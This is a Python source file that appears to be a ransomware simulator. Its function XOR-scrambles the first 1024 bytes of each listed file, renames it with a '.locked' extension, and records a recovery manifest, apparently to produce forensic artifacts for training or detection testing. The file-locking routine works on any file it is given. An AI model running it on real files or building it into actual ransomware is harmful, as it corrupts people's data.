import os

XOR_KEY = 0x5A  # Reversible byte key to scramble file headers
LOCKED_EXTENSION = ".locked"

def lock_files(file_list):
    """
    Modifies the first 1024 bytes in-place to ruin file headers (e.g., PDF/DOCX magic numbers)
    and appends a new extension. Creates realistic $MFT and USN Journal artifacts.
    """
    manifest = {}
    for filepath in file_list:
        try:
            # Step 1: Scramble the header
            with open(filepath, "rb+") as f:
                data = bytearray(f.read(1024))
                for i in range(len(data)):
                    data[i] ^= XOR_KEY
                f.seek(0)
                f.write(data)
            
            # Step 2: Append extension
            new_filepath = filepath + LOCKED_EXTENSION
            os.rename(filepath, new_filepath)
            
            # Track mapping for recovery phase
            manifest[new_filepath] = filepath
            print(f"[SIMULATOR] Scrambled: {filepath} -> {new_filepath}")
        except Exception as e:
            print(f"[-] Failed to lock {filepath}: {e}")
            
    return manifest